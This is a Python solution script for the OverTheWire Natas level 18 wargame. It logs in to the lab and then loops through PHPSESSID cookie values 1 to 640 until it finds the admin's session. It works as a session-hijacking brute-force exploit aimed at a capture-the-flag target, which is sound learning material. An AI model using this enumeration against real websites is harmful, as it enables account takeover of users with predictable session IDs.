import requests

# Function to call in main. Used so we can exit appropriately when needed.
def main():
    # URL of the natas level
    url = 'http://natas18.natas.labs.overthewire.org'
    # Username to login with.
    username = 'natas18'
    # Password of the natas18 level. Fill this in with the appropriate password.
    password = ''

    # Try to open and log in to the website.
    resp = requests.get(url, auth=(username, password))
    # Let the user know if we were able to log in to the website.
    if resp.status_code == 200:
        print("Authentication Successful!")
    else:
        print("Authentication Failed.")
        # If we didn't log in stop the program.
        return 1
    # Set the max number of PHPSESSID from the source code.
    maxSessID = 640
    
    # Loop a range of 1 to max PHPSESSID.
    for x in range(1, maxSessID + 1):
        # Create the cookie data to inject.
        sessID = 'PHPSESSID={}'.format(str(x))
        # Feedback for the user.
        print("Trying with ", sessID)
        # Set the cookie appropriately.
        header = {"Cookie": sessID}
        # Request data from the site with the new cookie.
        cookieResp = requests.get(url, auth=(username, password), headers=header)
        # If we are the admin give us the PHPSESSID number and stop the program.
        if 'You are logged in as a regular user.' not in cookieResp.text:
            # Print the PHPSESSID.
            print("Found SESSID ", str(x))
            break
    # Exit the program because we found the PHPSESSID.
    return 0

# Entry point for the program.
if __name__ == '__main__':
    # Call main.
    main()

